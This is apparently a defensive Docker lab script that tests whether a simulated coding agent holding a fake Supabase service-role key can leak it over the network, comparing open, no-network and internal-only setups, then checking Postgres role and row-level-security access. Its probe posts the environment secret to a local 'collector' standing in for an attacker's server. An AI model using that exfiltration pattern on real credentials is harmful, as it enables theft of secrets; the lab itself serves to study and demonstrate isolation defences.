#!/bin/bash
# Lab: a coding agent that can read a key AND reach the network. Postgres 17 + python:3.13-slim, Docker networks.
# All keys are fake test strings. No real service is contacted except example.com (reachability only, key never sent).
set -u
N=agentlab
docker rm -f ${N}-db ${N}-sink >/dev/null 2>&1; docker network rm ${N}-internal ${N}-open >/dev/null 2>&1
docker network create ${N}-open >/dev/null
docker network create --internal ${N}-internal >/dev/null
docker run -d --rm --name ${N}-db --network ${N}-internal -e POSTGRES_PASSWORD=x postgres:17 >/dev/null
# a "collector" standing in for an attacker's server, on the open network
docker run -d --rm --name ${N}-sink --network ${N}-open python:3.13-slim python -c "
import http.server
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(s):
        b=s.rfile.read(int(s.headers['Content-Length'])); print('SINK RECEIVED:', b.decode(), flush=True); s.send_response(200); s.end_headers()
http.server.HTTPServer(('',8000),H).serve_forever()" >/dev/null
sleep 6
FAKE='FAKE-service-role-key-for-lab-only'
probe='
import os, urllib.request, socket
k=os.environ.get("SUPABASE_SERVICE_ROLE_KEY","(not set)")
print("key visible to agent:", "yes" if k!="(not set)" else "no")
for name,url,data in [("public internet (example.com, no key sent)","https://example.com",None),("collector (key in body)","http://agentlab-sink:8000",k.encode())]:
    try:
        r=urllib.request.urlopen(urllib.request.Request(url,data=data),timeout=5); print(" ",name,"-> reached, HTTP",r.status)
    except Exception as e: print(" ",name,"-> blocked:",type(e).__name__, str(e)[:70])
try:
    socket.create_connection(("agentlab-db",5432),timeout=3); print("  database agentlab-db:5432 -> reachable")
except Exception as e: print("  database agentlab-db:5432 -> unreachable:",type(e).__name__)
'
echo "== 1. Default: key in env, open network (the usual laptop / cloud sandbox default)"
docker run --rm --network ${N}-open -e SUPABASE_SERVICE_ROLE_KEY=$FAKE python:3.13-slim python -c "$probe"
echo "== 2. Same agent, --network none"
docker run --rm --network none -e SUPABASE_SERVICE_ROLE_KEY=$FAKE python:3.13-slim python -c "$probe"
echo "== 3. Agent on an --internal network with only the database (no internet), key NOT passed"
docker run --rm --network ${N}-internal python:3.13-slim python -c "$probe"
echo "== collector log (what an attacker's server saw)"
docker logs ${N}-sink 2>&1 | grep SINK || echo "(nothing)"
echo "== 4. Database side: what each role the agent might be given can read"
docker exec -i ${N}-db psql -U postgres -q <<'SQL'
\pset footer off
create role authenticated nologin; create role service_role nologin bypassrls;
create table public.profiles(id int primary key, email text, phone text);
create table public.todos(id int primary key, owner int, title text);
alter table public.profiles enable row level security; alter table public.todos enable row level security;
insert into public.profiles values (1,'alice@example.test','+44 7700 900001'),(2,'bob@example.test','+44 7700 900002');
insert into public.todos values (1,1,'a'),(2,2,'b');
grant select on all tables in schema public to authenticated, service_role;
create schema dev; create table dev.todos_copy as select * from public.todos;
-- the agent role: its own login, no BYPASSRLS, rights only on the dev schema
create role agent_dev login password 'x' noinherit;
grant usage on schema dev to agent_dev; grant all on all tables in schema dev to agent_dev;
\echo '-- as service_role (what the key gives you): rows in profiles'
set role service_role; select count(*) as profiles_rows from public.profiles; reset role;
\echo '-- as agent_dev: dev.todos_copy, then public.profiles'
set role agent_dev; select count(*) as dev_rows from dev.todos_copy;
select count(*) from public.profiles;
reset role;
\echo '-- agent_dev given SELECT on profiles by mistake, but no policy: RLS still returns'
grant usage on schema public to agent_dev; grant select on public.profiles to agent_dev;
set role agent_dev; select count(*) as profiles_rows_visible from public.profiles; reset role;
select version();
SQL
docker rm -f ${N}-db ${N}-sink >/dev/null 2>&1; docker network rm ${N}-internal ${N}-open >/dev/null
